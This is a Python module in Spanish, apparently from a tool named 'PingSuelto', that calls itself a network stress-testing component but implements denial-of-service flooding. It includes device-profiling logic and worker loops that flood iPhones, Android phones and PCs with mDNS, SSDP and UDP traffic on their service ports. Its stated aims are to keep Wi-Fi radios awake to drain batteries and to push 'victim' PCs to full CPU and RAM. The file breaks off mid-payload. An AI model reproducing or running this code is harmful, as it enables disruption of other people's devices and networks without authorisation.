"""
Módulo de Pruebas de Estrés y Resiliencia de Red — PingSuelto
Optimizado con sockets CPython nativos para máxima tasa de paquetes (PPS),
protección estricta de la CPU del host local y telemetría en tiempo real.
Soporte bidireccional avanzado: Ordenadores (PC Windows/Linux) y Dispositivos
Móviles (Apple iOS iPhone/iPad, Android Samsung/Xiaomi/Huawei/Google Pixel).
"""

import time
import random
import threading
import socket
import subprocess
import os
import struct
import ctypes
import ssl
import concurrent.futures
from modulos.config import _estado, DIR_BASE

# ── GENERADOR DE CONSULTAS MDNS / BONJOUR RFC 6762 ───────────────────────────

def _build_mdns_query(qname_str: str, qtype: int = 12) -> bytes:
    """
    Construye un paquete de consulta DNS/mDNS válido según RFC 6762.
    Header: ID=aleatorio, Flags=0x0000, QDCOUNT=1, ANCOUNT=0, NSCOUNT=0, ARCOUNT=0.
    Question: Labels codificados + QTYPE (12 = PTR) + QCLASS (0x8001 = IN con bit QU).
    El bit QU (0x8000) solicita respuesta unicast obligatoria al dispositivo emisor.
    """
    hdr = struct.pack("!HHHHHH", random.randint(1, 65535), 0x0000, 1, 0, 0, 0)
    parts = qname_str.strip(".").split(".")
    qname = b"".join(bytes([len(p.encode("utf-8"))]) + p.encode("utf-8") for p in parts) + b"\x00"
    footer = struct.pack("!HH", qtype, 0x8001)
    return hdr + qname + footer


def _mutate_dns_id(pkt_bytes: bytes) -> bytes:
    """Sustituye los primeros 2 bytes (Transaction ID) para invalidar la caché de deduplicación."""
    return struct.pack("!H", random.randint(1, 65535)) + pkt_bytes[2:]


# Servicios Bonjour clave en dispositivos Apple (iOS / macOS)
_APPLE_MDNS_SERVICES = [
    "_services._dns-sd._udp.local",
    "_airplay._tcp.local",
    "_apple-mobdev2._tcp.local",
    "_companion-link._tcp.local",
    "_raop._tcp.local",
    "_sleep-proxy._udp.local",
    "_touch-able._tcp.local",
    "_homekit._tcp.local"
]

# Servicios clave en dispositivos Android / Smart Devices
_ANDROID_MDNS_SERVICES = [
    "_googlecast._tcp.local",
    "_services._dns-sd._udp.local",
    "_android-tv-remote._tcp.local",
    "_spotify-connect._tcp.local"
]

# Datagramas de búsqueda SSDP / UPnP RFC para Android y Smart TVs
def _get_ssdp_packets(target_ip: str) -> list:
    """Genera datagramas SSDP M-SEARCH válidos tanto en multicast como unicast directo."""
    st_list = [
        "ssdp:all",
        "upnp:rootdevice",
        "urn:dial-multiscreen-org:service:dial:1",
        "urn:schemas-upnp-org:device:MediaRenderer:1",
        "urn:schemas-upnp-org:service:ContentDirectory:1"
    ]
    pkts = []
    for st in st_list:
        pkts.append(
            f'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: "ssdp:discover"\r\nMX: 1\r\nST: {st}\r\n\r\n'.encode()
        )
        pkts.append(
            f'M-SEARCH * HTTP/1.1\r\nHOST: {target_ip}:1900\r\nMAN: "ssdp:discover"\r\nMX: 2\r\nST: {st}\r\n\r\n'.encode()
        )
    return pkts


class StressModule:
    """
    Motor avanzado para pruebas de estrés de red y análisis de resiliencia.
    Incorpora:
      - Sockets nativos CPython para inundación UDP Multi-Port de ultra alta velocidad
        (saturación de DPC / interrupciones IRQ para ralentizar PCs).
      - Inundación especializada para móviles Apple iOS (iPhone/iPad): ráfagas mDNS
        Bonjour con respuesta unicast (QU), AirPlay y drenaje de radio Wi-Fi.
      - Inundación especializada para móviles Android (Samsung/Xiaomi/Pixel): ráfagas SSDP
        UPnP, Google Cast, SmartThings y ruptura de reposo 802.11 DTIM.
      - Inundación universal de radio Wi-Fi móvil que colapsa cualquier smartphone.
      - Inundación SYN con rotación de IP origen para evitar el auto-RST de Windows.
      - Agotamiento de sockets TCP con 3-way handshake completo (evita SYN Cookies).
      - Inundación ICMP optimizada y worker HTTP verificado sin paquetes fantasma.
      - Monitor de latencia Layer 2 (SendARP) en tiempo real con resolución <1ms.
    """

    def __init__(self, logger_engine):
        self.logger = logger_engine
        self.user_agents = self._load_user_agents()

        # Telemetría y estadísticas de red
        self._lock = threading.Lock()
        self._pkt_count = 0
        self._bytes_sent = 0
        self._start_time = 0.0
        self._last_calc_time = 0.0
        self._last_pkt_snapshot = 0
        self._last_bytes_snapshot = 0
        self._current_pps = 0.0
        self._current_mbps = 0.0
        self._target_latency = None  # en ms (float) o None si timeout
        self._active_workers = 0
        self._duration = 0
        self._target_profile = "auto"

    def _load_user_agents(self):
        """Carga la lista de User-Agents desde el fichero de datos."""
        base = DIR_BASE or os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        ua_file = os.path.join(base, "data", "useragents.txt")
        if os.path.exists(ua_file):
            try:
                with open(ua_file, "r", encoding="utf-8") as f:
                    uas = [line.strip() for line in f if line.strip()]
                    if uas:
                        return uas
            except Exception:
                pass
        return [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.6167.143 Mobile Safari/537.36"
        ]

    # ── MÉTODOS DE CONSULTA DE TELEMETRÍA ────────────────────────────────────

    def get_pkt_count(self) -> int:
        """Devuelve el contador acumulado de paquetes/peticiones enviadas (Thread-Safe)."""
        with self._lock:
            return self._pkt_count

    def get_pps(self) -> float:
        """Devuelve los paquetes/solicitudes por segundo actuales."""
        with self._lock:
            return self._current_pps

    def get_mbps(self) -> float:
        """Devuelve la tasa actual de transferencia en Megabytes por segundo (MB/s)."""
        with self._lock:
            return self._current_mbps

    def get_target_latency(self):
        """Devuelve la última latencia medida del objetivo en ms, o None si hay timeout."""
        with self._lock:
            return self._target_latency

    def get_active_workers(self) -> int:
        """Devuelve el número de hilos de trabajo reales desplegados."""
        with self._lock:
            return self._active_workers

    def get_stats(self) -> dict:
        """Devuelve un diccionario completo de telemetría."""
        with self._lock:
            now = time.time()
            elapsed = round(now - self._start_time, 1) if self._start_time else 0.0
            return {
                "pkts": self._pkt_count,
                "bytes": self._bytes_sent,
                "pps": self._current_pps,
                "mbps": self._current_mbps,
                "latency_ms": self._target_latency,
                "active_workers": self._active_workers,
                "elapsed": elapsed,
                "duration": self._duration,
                "profile": self._target_profile
            }

    # ── AUTO-DETECCIÓN DE PERFIL DE DISPOSITIVO ──────────────────────────────

    def detect_target_profile(self, ip_target: str) -> tuple:
        """
        Deduce si el objetivo es un Móvil Apple (iOS), Android o un PC.
        Devuelve (perfil_id, nombre_legible, modo_recomendado, puerto_recomendado).
        """
        try:
            from modulos.device_db import obtener_dispositivo_por_ip
            dev = obtener_dispositivo_por_ip(ip_target)
            if dev:
                os_str = (dev.get("os") or "").lower()
                fab_str = (dev.get("fabricante") or "").lower()
                host_str = (dev.get("hostname") or "").lower()

                # 1. Comprobación Apple
                if any(k in os_str or k in fab_str or k in host_str for k in ["apple", "iphone", "ipad", "ios", "mac", "darwin"]):
                    return (
                        "apple",
                        dev.get("os") or "Apple iPhone / iPad",
                        "Mobile Stress — Apple iOS (iPhone / iPad / mDNS)",
                        5353
                    )

                # 2. Comprobación Android
                if any(k in os_str or k in fab_str or k in host_str for k in ["android", "samsung", "xiaomi", "redmi", "poco", "huawei", "pixel", "oneplus", "oppo", "vivo", "motorola"]):
                    return (
                        "android",
                        f"Android ({dev.get('fabricante') or 'Smartphone'})",
                        "Mobile Stress — Android (Samsung / Xiaomi / SSDP)",
                        1900
                    )

                # 3. Comprobación PC
                if any(k in os_str or k in fab_str or k in host_str for k in ["windows", "linux", "dell", "hp", "lenovo", "asus", "acer", "msi"]):
                    return (
                        "pc",
                        dev.get("os") or "PC / Ordenador",
                        "PC Slowdown — Modo Extremo (Todos)",
                        0
                    )
        except Exception:
            pass

        # Por defecto universal para móviles y hosts de red
        return (
            "universal",
            "Móvil Universal / Wi-Fi",
            "Mobile Stress — Universal (iOS / Android / Radio)",
            0
        )

    # ── CONTROL DE INICIO Y PARADA ───────────────────────────────────────────

    def start_stress(self, ip_target, port, mode, threads, use_ua_rotation, write_callback, stop_callback, duration=0, target_profile="auto"):
        """Inicia la prueba de estrés de red supervisada en un hilo en segundo plano."""
        needs_scapy = mode in ["SYN Flood", "Ping Flood"]
        if needs_scapy:
            if not hasattr(self, '_scapy_available'):
                try:
                    from scapy.all import conf
                    conf.verb = 0
                    self._scapy_available = True
                except ImportError:
                    self._scapy_available = False
                    write_callback("✗ Scapy o Npcap no disponible en el sistema.\n")
                    return False
            if not self._scapy_available:
                return False

        if "stress" in _estado:
            _estado["stress"].set()
        if "ddos" in _estado:
            _estado["ddos"].set()

        threading.Thread(
            target=self._stress_loop,
            args=(ip_target, port, mode, threads, use_ua_rotation, write_callback, stop_callback, duration, target_profile),
            daemon=True
        ).start()
        return True

    # Alias de compatibilidad
    start_attack = start_stress

    def stop_stress(self, write_callback):
        """Detiene la prueba de estrés de forma limpia."""
        if "stress" in _estado:
            _estado["stress"].clear()
        if "ddos" in _estado:
            _estado["ddos"].clear()
        write_callback("● Prueba de estrés detenida.\n")
        self.logger.log("[Satura] Detenido por el usuario.", "warn")

    # Alias de compatibilidad
    stop_attack = stop_stress

    # ── MEDIDOR DE LATENCIA EN TIEMPO REAL (LAYER 2 ARP & TCP) ───────────────

    def _measure_target_latency(self, ip_target: str, port: int = 80):
        """
        Mide la latencia real hacia el objetivo de forma no bloqueante:
          1. Layer 2 SendARP (Windows iphlpapi) con timeout ultra-corto (0.35s) mediante ThreadPool:
             Mide el tiempo de respuesta del chip de red a nivel hardware sin depender de cortafuegos.
             Si el objetivo se satura y no responde, detecta el timeout en 350ms en lugar de bloquear
             la telemetría durante 3+ segundos.
          2. TCP Connect ultra-rápido (0.3s) si hay puerto activo.
          3. Ping ICMP ligero del sistema (350ms timeout).
        """
        # 1. Probar SendARP en Windows con límite estricto de timeout
        if os.name == 'nt' and hasattr(ctypes.windll, 'iphlpapi'):
            try:
                dest_ip = struct.unpack('<I', socket.inet_aton(ip_target))[0]
                mac_addr = (ctypes.c_ubyte * 6)()
                mac_len = ctypes.c_ulong(6)

                def _raw_sendarp():
                    t0 = time.perf_counter()
                    res = ctypes.windll.iphlpapi.SendARP(dest_ip, 0, ctypes.byref(mac_addr), ctypes.byref(mac_len))
                    t1 = time.perf_counter()
                    if res == 0:
                        return round((t1 - t0) * 1000.0, 1)
                    return None

                with concurrent.futures.ThreadPoolExecutor(max_workers=1) as ex:
                    fut = ex.submit(_raw_sendarp)
                    try:
                        lat = fut.result(timeout=0.35)
                        if lat is not None:
                            return lat
                    except concurrent.futures.TimeoutError:
                        return None  # Saturado (sin respuesta ARP)
            except Exception:
                pass

        # 2. Probar TCP connect si hay puerto válido (>0)
        eff_port = int(port) if (port and int(port) > 0) else 0
        if eff_port > 0:
            try:
                t0 = time.perf_counter()
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.3)
                s.connect((ip_target, eff_port))
                s.close()
                return round((time.perf_counter() - t0) * 1000.0, 1)
            except Exception:
                pass

        # 3. Probar Ping ICMP ligero del sistema
        try:
            res = subprocess.run(
                ['ping', '-n', '1', '-w', '350', ip_target],
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
                timeout=0.5,
                creationflags=0x08000000 if os.name == 'nt' else 0
            )
            out = res.stdout.decode('latin-1', errors='ignore')
            import re
            m = re.search(r'(?:tiempo|time)[=<](\d+)m', out, re.IGNORECASE)
            if m:
                return float(m.group(1))
            elif '<1m' in out:
                return 1.0
            else:
                m2 = re.search(r'(?:Media|Average)\s*=\s*(\d+)ms', out, re.IGNORECASE)
                if m2:
                    return float(m2.group(1))
        except Exception:
            pass

        return None

    def _monitor_latency(self, ip_target, port):
        """Mide periódicamente la latencia hacia el objetivo de forma fluida y no intrusiva."""
        is_active = _estado.get("stress") or _estado.get("ddos")
        while is_active and is_active.is_set():
            lat = self._measure_target_latency(ip_target, port)
            with self._lock:
                self._target_latency = lat

            # Pausa de 0.8s entre sondeos
            for _ in range(8):
                if not (is_active and is_active.is_set()):
                    break
                time.sleep(0.1)

    # ── WORKERS ESPECIALIZADOS PARA DISPOSITIVOS MÓVILES (APPLE / ANDROID) ───

    def _worker_mobile_apple(self, ip_target, port=5353):
        """
        Worker especializado para dispositivos Apple (iPhone, iPad, iPod, Mac, Apple Watch).
        Estrategia de saturación multi-vector optimizada:
          1. Ráfagas masivas de consultas mDNS/Bonjour RFC 6762 válidas a UDP 5353
             con el bit QU (Unicast Response) activado y Transaction IDs únicos para
             forzar a mDNSResponder a procesar cada paquete individualmente.
          2. Bombardeo de servicios Apple propietarios: AirPlay (7000/5000), AWDL (8770),
             sincronización iOS (62078), APNs (5223), HomeKit (51827), Matter/Thread (5540),
             AirDrop HTTPS (443), Handoff/Continuity (49152-65535).
          3. Ruptura de reposo 802.11 (DTIM / Power-Save Buster): alterna ráfagas MTU (1472B)
             y tramas mínimas (32B) para impedir el reposo del chip Wi-Fi, saturar
             los descriptores DMA del controlador WLAN y drenar la batería.
          4. Consultas DNS inversas y TXT para forzar respuestas pesadas del daemon mDNS.
        Protección del host local: prioridad BELOW_NORMAL + socket non-blocking.
        """
        is_active = _estado.get("stress") or _estado.get("ddos")

        # ── PROTECCIÓN LOCAL ─────────────────────────────────────────────
        try:
            if os.name == 'nt':
                handle = ctypes.windll.kernel32.GetCurrentThread()
                ctypes.windll.kernel32.SetThreadPriority(handle, -1)
            else:
                os.nice(10)
        except Exception:
            pass

        target_mdns_port = int(port) if (port and int(port) > 0) else 5353

        # Pre-generar templates mDNS con distintos QTYPE para evitar deduplicación
        mdns_templates_ptr = [_build_mdns_query(srv, 12) for srv in _APPLE_MDNS_SERVICES]  # PTR
        mdns_templates_txt = [_build_mdns_query(srv, 16) for srv in _APPLE_MDNS_SERVICES]  # TXT
        mdns_templates_srv = [_build_mdns_query(srv, 33) for srv in _APPLE_MDNS_SERVICES]  # SRV
        mdns_templates_any = [_build_mdns_query(srv, 255) for srv in _APPLE_MDNS_SERVICES] # ANY
        all_mdns = mdns_templates_ptr + mdns_templates_txt + mdns_templates_srv + mdns_templates_any

        # Puertos propietarios Apple que generan procesamiento en iOS/macOS
        apple_service_ports = [
            target_mdns_port,  # mDNS Bonjour
            7000, 5000,        # AirPlay video / audio
            8770,              # AWDL (AirDrop peer)
            62078,             # lockdownd (sincronización USB/Wi-Fi)
            5223,              # APNs (Apple Push Notification)
            51827,             # HomeKit Accessory Protocol
            5540,              # Matter / Thread (IoT Apple)
            3689,              # Digital Audio Access (DAAP iTunes)
            443,               # AirDrop HTTPS / iCloud relay
            53, 123,           # DNS / NTP
            49152, 49153, 49154, 49155,  # Handoff / Continuity ports
        ]

        # Payloads pre-generados
        payload_tiny = os.urandom(32)
        payload_small = os.urandom(64)
        payload_mtu = os.urandom(1472)
        irq_payloads = [payload_tiny] * 6 + [payload_small] * 4

        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 524288)
            except Exception:
                try:
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 262144)
                except Exception:
                    pass
            sock.setblocking(False)
        except Exception:
            return

        while is_active and is_active.is_set():
            sent_bytes = 0
            sent_pkts = 0
            try:
                # 1. Ráfaga masiva de consultas mDNS con IDs únicos y QTYPEs variados
                for _ in range(20):
                    tmpl = random.choice(all_mdns)
                    pkt = _mutate_dns_id(tmpl)
                    try:
                        sock.sendto(pkt, (ip_target, target_mdns_port))
                        sent_bytes += len(pkt)
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                # 2. Bombardeo a servicios Apple propietarios
                for _ in range(15):
                    p = random.choice(apple_service_ports)
                    pkt = random.choice(irq_payloads)
                    try:
                        sock.sendto(pkt, (ip_target, p))
                        sent_bytes += len(pkt)
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                # 3. Ruptura de reposo Wi-Fi (DTIM Buster) con tramas MTU alternadas
                for _ in range(15):
                    dst_p = random.randint(49152, 65535)
                    try:
                        sock.sendto(payload_mtu, (ip_target, dst_p))
                        sent_bytes += 1472
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                # 4. Micro-ráfagas adicionales a puertos bajos para saturar el firewall de iOS
                for _ in range(10):
                    dst_p = random.randint(1, 1023)
                    try:
                        sock.sendto(payload_tiny, (ip_target, dst_p))
                        sent_bytes += 32
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                if sent_pkts > 0:
                    with self._lock:
                        self._pkt_count += sent_pkts
                        self._bytes_sent += sent_bytes

                time.sleep(0.00005)

            except Exception:
                time.sleep(0.001)

        try:
            sock.close()
        except Exception:
            pass

    def _worker_mobile_android(self, ip_target, port=1900):
        """
        Worker especializado para dispositivos Android (Samsung, Xiaomi, Huawei, Pixel, etc.).
        Estrategia de saturación multi-vector optimizada:
          1. Inundación masiva del puerto UDP 1900 con peticiones SSDP M-SEARCH válidas.
          2. Ráfagas mDNS (5353) con consultas Google Cast, Android TV Remote, Spotify Connect.
          3. Saturación de puertos multimedia/propietarios: Google Cast (8008/8009), Miracast (7236),
             Samsung SmartThings/QuickShare (8001/8002/56700), Samsung DeX Wireless (19400),
             Xiaomi MIUI Cast (4747), ADB Wi-Fi (5555), Nearby Share/Quick Share (1800x).
          4. Ruptura de reposo Wi-Fi 802.11 (DTIM Buster): satura ksoftirqd y net_rx_action
             del kernel Linux-Android con alternancia agresiva de tramas pequeñas y MTU.
        Protección del host local: prioridad BELOW_NORMAL + socket non-blocking.
        """
        is_active = _estado.get("stress") or _estado.get("ddos")

        # ── PROTECCIÓN LOCAL ─────────────────────────────────────────────
        try:
            if os.name == 'nt':
                handle = ctypes.windll.kernel32.GetCurrentThread()
                ctypes.windll.kernel32.SetThreadPriority(handle, -1)
            else:
                os.nice(10)
        except Exception:
            pass

        target_ssdp_port = int(port) if (port and int(port) > 0) else 1900

        # Templates mDNS para Android con múltiples QTYPEs
        android_mdns_ptr = [_build_mdns_query(srv, 12) for srv in _ANDROID_MDNS_SERVICES]
        android_mdns_txt = [_build_mdns_query(srv, 16) for srv in _ANDROID_MDNS_SERVICES]
        android_mdns_any = [_build_mdns_query(srv, 255) for srv in _ANDROID_MDNS_SERVICES]
        all_android_mdns = android_mdns_ptr + android_mdns_txt + android_mdns_any

        ssdp_pkts = _get_ssdp_packets(ip_target)

        # Puertos de servicios Android/Samsung/Xiaomi que generan procesamiento en el kernel
        android_service_ports = [
            target_ssdp_port,          # SSDP UPnP
            5353,                      # mDNS
            8008, 8009,                # Google Cast HTTP/HTTPS
            7236,                      # Miracast RTSP
            8001, 8002, 56700,         # Samsung SmartThings / SmartView
            19400,                     # Samsung DeX Wireless
            4747,                      # Xiaomi MIUI Cast / Screen Mirror
            5555,                      # ADB Wi-Fi (debug)
            18000, 18001,              # Nearby Share / Quick Share
            53, 123,                   # DNS / NTP
            443, 80,                   # HTTPS / HTTP
        ]

        # Payloads pre-generados
        payload_tiny = os.urandom(32)
        payload_small = os.urandom(64)
        payload_mtu = os.urandom(1472)
        irq_payloads = [payload_tiny] * 6 + [payload_small] * 4

        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 524288)
            except Exception:
                try:
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 262144)
                except Exception:
                    pass
            sock.setblocking(False)
        except Exception:
            return

        while is_active and is_active.is_set():
            sent_bytes = 0
            sent_pkts = 0
            try:
                # 1. Ráfaga masiva SSDP M-SEARCH UPnP
                for _ in range(18):
                    ssdp_pkt = random.choice(ssdp_pkts)
                    try:
                        sock.sendto(ssdp_pkt, (ip_target, target_ssdp_port))
                        sent_bytes += len(ssdp_pkt)
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                # 2. Ráfaga mDNS con QTYPEs variados (PTR/TXT/ANY)
                for _ in range(15):
                    tmpl = random.choice(all_android_mdns)
                    pkt = _mutate_dns_id(tmpl)
                    try:
                        sock.sendto(pkt, (ip_target, 5353))
                        sent_bytes += len(pkt)
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                # 3. Bombardeo a servicios Android propietarios
                for _ in range(12):
                    sp = random.choice(android_service_ports)
                    pkt = random.choice(irq_payloads)
                    try:
                        sock.sendto(pkt, (ip_target, sp))
                        sent_bytes += len(pkt)
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                # 4. Ruptura DTIM Wi-Fi con MTU en puertos dinámicos
                for _ in range(15):
                    dst_p = random.randint(1024, 65535)
                    try:
                        sock.sendto(payload_mtu, (ip_target, dst_p))
                        sent_bytes += 1472
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                if sent_pkts > 0:
                    with self._lock:
                        self._pkt_count += sent_pkts
                        self._bytes_sent += sent_bytes

                time.sleep(0.00005)

            except Exception:
                time.sleep(0.001)

        try:
            sock.close()
        except Exception:
            pass

    def _worker_mobile_universal(self, ip_target, port=0):
        """
        Worker universal para cualquier dispositivo móvil o tablet (iOS + Android + otros).
        Combina todos los vectores de forma entrelazada para máximo impacto independientemente
        del fabricante o sistema operativo del dispositivo:
          - Consultas mDNS Bonjour + Google Cast con IDs únicos y QTYPEs variados (5353).
          - Peticiones SSDP M-SEARCH válidas para UPnP / DLNA / Cast (1900).
          - Bombardeo a todos los servicios móviles conocidos: AirPlay, Cast, AWDL, SmartThings,
            DeX, Miracast, MIUI Cast, ADB, HomeKit, Matter, Nearby Share.
          - Ruptura total de reposo Wi-Fi (DTIM/PS-Poll Buster) con tramas alternadas.
          - Micro-ráfagas a puertos bajos para saturar el firewall del dispositivo.
        Protección del host local: prioridad BELOW_NORMAL + socket non-blocking.
        """
        is_active = _estado.get("stress") or _estado.get("ddos")

        # ── PROTECCIÓN LOCAL ─────────────────────────────────────────────
        try:
            if os.name == 'nt':
                handle = ctypes.windll.kernel32.GetCurrentThread()
                ctypes.windll.kernel32.SetThreadPriority(handle, -1)
            else:
                os.nice(10)
        except Exception:
            pass

        # Templates mDNS combinados Apple + Android con múltiples QTYPEs
        all_services = _APPLE_MDNS_SERVICES + _ANDROID_MDNS_SERVICES
        all_mdns = []
        for srv in all_services:
            all_mdns.append(_build_mdns_query(srv, 12))   # PTR
            all_mdns.append(_build_mdns_query(srv, 16))   # TXT
            all_mdns.append(_build_mdns_query(srv, 255))  # ANY

        ssdp_pkts = _get_ssdp_packets(ip_target)

        # Todos los puertos de servicios móviles (Apple + Android + universales)
        mobile_all_ports = [
            5353, 1900,                # mDNS / SSDP
            7000, 5000,                # AirPlay video / audio
            8008, 8009,                # Google Cast
            7236,                      # Miracast
            8770,                      # Apple AWDL
            62078,                     # iOS lockdownd
            5223,                      # APNs
            51827,                     # HomeKit
            5540,                      # Matter / Thread
            8001, 8002, 56700,         # Samsung SmartThings / SmartView
            19400,                     # Samsung DeX Wireless
            4747,                      # Xiaomi MIUI Cast
            5555,                      # ADB Wi-Fi
            18000, 18001,              # Nearby Share / Quick Share
            3689,                      # DAAP (iTunes)
            53, 123, 443, 80,          # DNS / NTP / HTTPS / HTTP
        ]

        # Payloads pre-generados
        payload_tiny = os.urandom(32)
        payload_small = os.urandom(64)
        payload_mtu = os.urandom(1472)
        irq_payloads = [payload_tiny] * 6 + [payload_small] * 4

        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 524288)
            except Exception:
                try:
                    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 262144)
                except Exception:
                    pass
            sock.setblocking(False)
        except Exception:
            return

        while is_active and is_active.is_set():
            sent_bytes = 0
            sent_pkts = 0
            try:
                # 1. Consultas mDNS (Apple + Android) con IDs únicos y QTYPEs variados
                for _ in range(18):
                    tmpl = random.choice(all_mdns)
                    p_mdns = _mutate_dns_id(tmpl)
                    try:
                        sock.sendto(p_mdns, (ip_target, 5353))
                        sent_bytes += len(p_mdns)
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                # 2. Consultas SSDP UPnP masivas
                for _ in range(15):
                    p_ssdp = random.choice(ssdp_pkts)
                    try:
                        sock.sendto(p_ssdp, (ip_target, 1900))
                        sent_bytes += len(p_ssdp)
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                # 3. Bombardeo a todos los servicios móviles (Apple + Android + universales)
                for _ in range(12):
                    p = random.choice(mobile_all_ports)
                    pkt = random.choice(irq_payloads)
                    try:
                        sock.sendto(pkt, (ip_target, p))
                        sent_bytes += len(pkt)
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                # 4. Inundación DTIM / PS-Poll Buster con tramas MTU alternadas
                for _ in range(15):
                    dst_p = random.randint(1024, 65535)
                    try:
                        sock.sendto(payload_mtu, (ip_target, dst_p))
                        sent_bytes += 1472
                        sent_pkts += 1
                    except (OSError, BlockingIOError):
                        pass

                if sent_pkts > 0:
                    with self._lock:
                        self._pkt_count += sent_pkts
                        self._bytes_sent += sent_bytes

                time.sleep(0.00005)

            except Exception:
                time.sleep(0.001)

        try:
            sock.close()
        except Exception:
            pass

    # Alias de compatibilidad
    _worker_mobile_stress = _worker_mobile_universal

    # ── WORKERS PARA ORDENADORES (PC WINDOWS / LINUX) Y SERVIDORES ───────────

    def _worker_pc_slowdown(self, ip_target, port, sub_mode="extreme"):
        """
        Worker avanzado dedicado a ralentizar PCs víctimas (Windows/Linux).
        Combina múltiples vectores de ataque simultáneamente para maximizar la
        saturación de CPU y RAM del sistema operativo remoto sin afectar al
        equipo local. Diseñado para llevar el consumo de recursos del objetivo
        al ~100% mediante:

        Vectores de saturación de CPU:
          - Tormenta IRQ/DPC: Paquetes pequeños a miles de puertos fuerzan una
            interrupción hardware + DPC por paquete, saturando ksoftirqd/ndis.sys.
          - Payloads de protocolo válidos (DNS, NetBIOS, SSDP, LLMNR, WSD) que
            obligan al kernel a parsear/decodificar cada paquete en capas superiores.
          - Fragmentación IP masiva que fuerza reensamblaje costoso en CPU.
          - Ráfagas multi-socket paralelas que multiplican las colas de recepción.

        Vectores de saturación de RAM:
          - Fragmentos IP incompletos que llenan los buffers de reensamblaje
            (ipfrag_high_thresh / IP reassembly cache) del kernel remoto.
          - Inundación conntrack a miles de puertos únicos por segundo que llena
            la tabla de seguimiento de conexiones (netfilter/WFP) en RAM.
          - Payloads MTU máximo (1472B) que llenan los ring buffers del NIC y
            los socket receive buffers del kernel, consumiendo páginas de memoria.
          - DNS queries válidas con nombres largos que fuerzan allocaciones dinámicas.

        Sub-modos disponibles:
          - "irq_storm": Tormenta IRQ masiva + payloads de protocolo para CPU.
          - "bandwidth": Saturar ancho de banda + fragmentación para RAM.
          - "socket_table": Agotar conntrack + buffers para RAM.
          - "extreme": Los 3 vectores entrelazados (máxima saturación CPU+RAM).

        Protección del host local:
          - Baja la prioridad del hilo a BELOW_NORMAL (Windows) o nice +10 (Linux).
          - Pool de sockets con SO_SNDBUF grande para minimizar syscalls.
          - Sleep adaptativo para mantener alta tasa sin saturar la CPU local.
        """
        is_active = _estado.get("stress") or _estado.get("ddos")

        # ── PROTECCIÓN LOCAL: Bajar prioridad del hilo de trabajo ──────────
        try:
            if os.name == 'nt':
                handle = ctypes.windll.kernel32.GetCurrentThread()
                ctypes.windll.kernel32.SetThreadPriority(handle, -1)  # BELOW_NORMAL
            else:
                os.nice(10)
        except Exception:
            pass

        # ── Preparación de payloads pre-generados (evita generación en bucle) ──

        # Payload MTU máximo para saturación de ancho de banda y RAM
        payload_mtu = os.urandom(1472)
        # Payloads variados para IRQ storm (distintos tamaños fuerzan distinto procesamiento)
        payload_tiny = os.urandom(32)       # Ultra-pequeño: máxima tasa de interrupciones
        payload_small = os.urandom(64)      # Pequeño: alto PPS
        payload_medium = os.urandom(512)    # Medio: llena colas intermedias
        payload_large = os.urandom(1024)    # Grande: consume más RAM en buffers del kernel
        # Payloads que fuerzan fragmentación IP y consumen RAM de reensamblaje
        payload_frag = os.urandom(1473)     # Superior al MTU: fuerza fragmentación IP
        payload_frag_big = os.urandom(4000) # Fragmentación múltiple: 3 fragmentos por paquete
        payload_frag_huge = os.urandom(8000) # Fragmentación pesada: 6 fragmentos, máxima RAM
        # Conjunto rotativo de payloads para IRQ storm (ponderado hacia los más pequeños)
        irq_payloads = [payload_tiny] * 6 + [payload_small] * 4 + [payload_medium] * 2 + [payload_large] * 1

        # ── Payloads de protocolo válidos (fuerzan parsing en capas superiores del kernel) ──

        # DNS Query válida: fuerza al resolver DNS del objetivo a procesar y responder
        # Nombre largo para forzar más allocaciones dinámicas en RAM
        dns_query = struct.pack("!HHHHHH", random.randint(1, 65535), 0x0100, 1, 0, 0, 0)
        for label in ["a" * 63, "b" * 63, "c" * 63, "test"]:
            dns_query += bytes([len(label)]) + label.encode()
        dns_query += b"\x00" + struct.pack("!HH", 255, 1)  # QTYPE=ANY, QCLASS=IN

        # NetBIOS Name Query: fuerza procesamiento en nbt.sys / nmbd
        netbios_query = (
            b"\x80\x01"      # Transaction ID
            b"\x01\x10"      # Flags: Name Query
            b"\x00\x01"      # Questions: 1
            b"\x00\x00\x00\x00\x00\x00"
            b"\x20"           # Length = 32
